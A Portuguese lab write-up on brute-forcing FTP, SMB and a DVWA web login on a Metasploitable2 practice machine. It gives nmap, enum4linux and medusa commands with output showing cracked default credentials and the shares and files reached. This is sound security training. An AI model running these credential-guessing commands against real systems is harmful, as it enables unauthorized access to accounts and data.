# ataques de força bruta em diferentes serviços 

Primeiramente exportei o IP da minha máquina
export IP=10.0.2.4

para a varredura inicial usei o nmap onde consegui as portas abertas
utilizei o seguinte comando: nmap -sC -sV -Pn --open $IP -o nmap_results.txt
onde:
 * -sC que utilizará o padrão de script
 * -sV Responsavel por trazer o serviço e a versão dos softwares rodando nas portas
 * -Pn para não pingar gerando menos ruído
 * --open para trazer apenas as portas abertas
 * $IP o IP do alvo que exportei anteriormente
 * -o redirecionará a saida para o arquivo nmap_results.txt

"não copiei todas para não ficar muito extenso"
PORT     STATE SERVICE     VERSION
21/tcp   open  ftp         vsftpd 2.3.4
|_ftp-anon: Anonymous FTP login allowed (FTP code 230)
| ftp-syst: 
|   STAT: 
| FTP server status:
|      Connected to 10.0.2.3
|      Logged in as ftp
|      TYPE: ASCII
|      No session bandwidth limit
|      Session timeout in seconds is 300
|      Control connection is plain text
|      Data connections will be plain text
|      vsFTPd 2.3.4 - secure, fast, stable
|_End of status
22/tcp   open  ssh         OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0)
| ssh-hostkey: 
|   1024 60:0f:cf:e1:c0:5f:6a:74:d6:90:24:fa:c4:d5:6c:cd (DSA)
|_  2048 56:56:24:0f:21:1d:de:a7:2b:ae:61:b1:24:3d:e8:f3 (RSA)
23/tcp   open  telnet      Linux telnetd
25/tcp   open  smtp        Postfix smtpd
| sslv2: 
|   SSLv2 supported
|   ciphers: 
|     SSL2_RC4_128_EXPORT40_WITH_MD5
|     SSL2_DES_192_EDE3_CBC_WITH_MD5
|     SSL2_DES_64_CBC_WITH_MD5
|     SSL2_RC2_128_CBC_WITH_MD5
|     SSL2_RC4_128_WITH_MD5
|_    SSL2_RC2_128_CBC_EXPORT40_WITH_MD5
|_ssl-date: 2025-10-09T03:41:34+00:00; 0s from scanner time.
| ssl-cert: Subject: commonName=ubuntu804-base.localdomain/organizationName=OCOSA/stateOrProvinceName=There is no such thing outside US/countryName=XX
| Not valid before: 2010-03-17T14:07:45
|_Not valid after:  2010-04-16T14:07:45
|_smtp-commands: metasploitable.localdomain, PIPELINING, SIZE 10240000, VRFY, ETRN, STARTTLS, ENHANCEDSTATUSCODES, 8BITMIME, DSN
53/tcp   open  domain      ISC BIND 9.4.2
| dns-nsid: 
|_  bind.version: 9.4.2
80/tcp   open  http        Apache httpd 2.2.8 ((Ubuntu) DAV/2)
|_http-title: Metasploitable2 - Linux
|_http-server-header: Apache/2.2.8 (Ubuntu) DAV/2
139/tcp  open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp  open  netbios-ssn Samba smbd 3.0.20-Debian (workgroup: WORKGROUP)

Utilizando o enum4linux consegui varios usernames salvei em um arquivo mas ainda faltava filtrar
para ficar apenas os nomes que realmente seriam de usuarios sendo:
msfadmin,user,backup e games

"Criei apenas uma lista pois usarei o mesmo pra user e pass"
echo "msfadmin\nuser\nbackup\ngames" > lista.txt

utilizando medusa para o bruteforce
medusa -h $IP -U lista_usuarios.txt -P lista_senhas.txt -M ftp -t 6 -O sucesso.txt

-h o ip da maquina
-U lista de usuarios
-P lista de senhas
-M serviço
-t número de tarefas 
-O salva os resultados de sucesso

cat sucesso.txt 
# Medusa v.2.3 (2025-10-09 00:38:44)
# medusa -h 10.0.2.4 -U lista.txt -P lista.txt -M ftp -t 6 -O sucesso.txt 
2025-10-09 00:38:44 ACCOUNT FOUND: [ftp] Host: 10.0.2.4 User: msfadmin Password: msfadmin [SUCCESS]
2025-10-09 00:38:44 ACCOUNT FOUND: [ftp] Host: 10.0.2.4 User: user Password: user [SUCCESS]
# Medusa has finished (2025-10-09 00:38:53).

ftp msfadmin@$IP 
Connected to 10.0.2.4.
220 (vsFTPd 2.3.4)
331 Please specify the password.
Password: msfadmin
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp> ls -la
229 Entering Extended Passive Mode (|||62867|).
150 Here comes the directory listing.
drwxr-xr-x    5 1000     1000         4096 May 20  2012 .
drwxr-xr-x    6 0        0            4096 Apr 16  2010 ..
lrwxrwxrwx    1 0        0               9 May 14  2012 .bash_history -> /dev/null
drwxr-xr-x    4 1000     1000         4096 Apr 17  2010 .distcc
-rw-------    1 0        0            4174 May 14  2012 .mysql_history
-rw-r--r--    1 1000     1000          586 Mar 16  2010 .profile
-rwx------    1 1000     1000            4 May 20  2012 .rhosts
drwx------    2 1000     1000         4096 May 18  2010 .ssh
-rw-r--r--    1 1000     1000            0 May 07  2010 .sudo_as_admin_successful
drwxr-xr-x    6 1000     1000         4096 Apr 28  2010 vulnerable
226 Directory send OK.


testando o smb
medusa -h $IP -U lista.txt -P lista.txt -M smbnt -t 6 -O sucesso.txt
2025-10-09 00:53:59 ACCOUNT FOUND: [smbnt] Host: 10.0.2.4 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
2025-10-09 00:53:59 ACCOUNT FOUND: [smbnt] Host: 10.0.2.4 User: user Password: user [SUCCESS (ADMIN$ - Access Allowed)]

smbclient -L //10.0.2.4 -U msfadmin
Password for [WORKGROUP\msfadmin]:

        Sharename       Type      Comment
        ---------       ----      -------
        print$          Disk      Printer Drivers
        tmp             Disk      oh noes!
        opt             Disk      
        IPC$            IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))
        ADMIN$          IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))
        msfadmin        Disk      Home Directories
Reconnecting with SMB1 for workgroup listing.

        Server               Comment
        ---------            -------

        Workgroup            Master
        ---------            -------
        WORKGROUP            METASPLOITABLE



utilizando o medusa no dvwa
medusa -h 127.0.0.1 -U users.txt -P pass.txt -M http \
 -m PAGE:'/DVWA/login.php' \                 
 -m FORM:'username=^USER^&password=^PASS^&Login=Login' \
 -m 'FAIL=Login failed' -t 6

2025-10-09 02:44:27 ACCOUNT FOUND: [http] Host: 127.0.0.1 User: admin Password: password [SUCCESS]
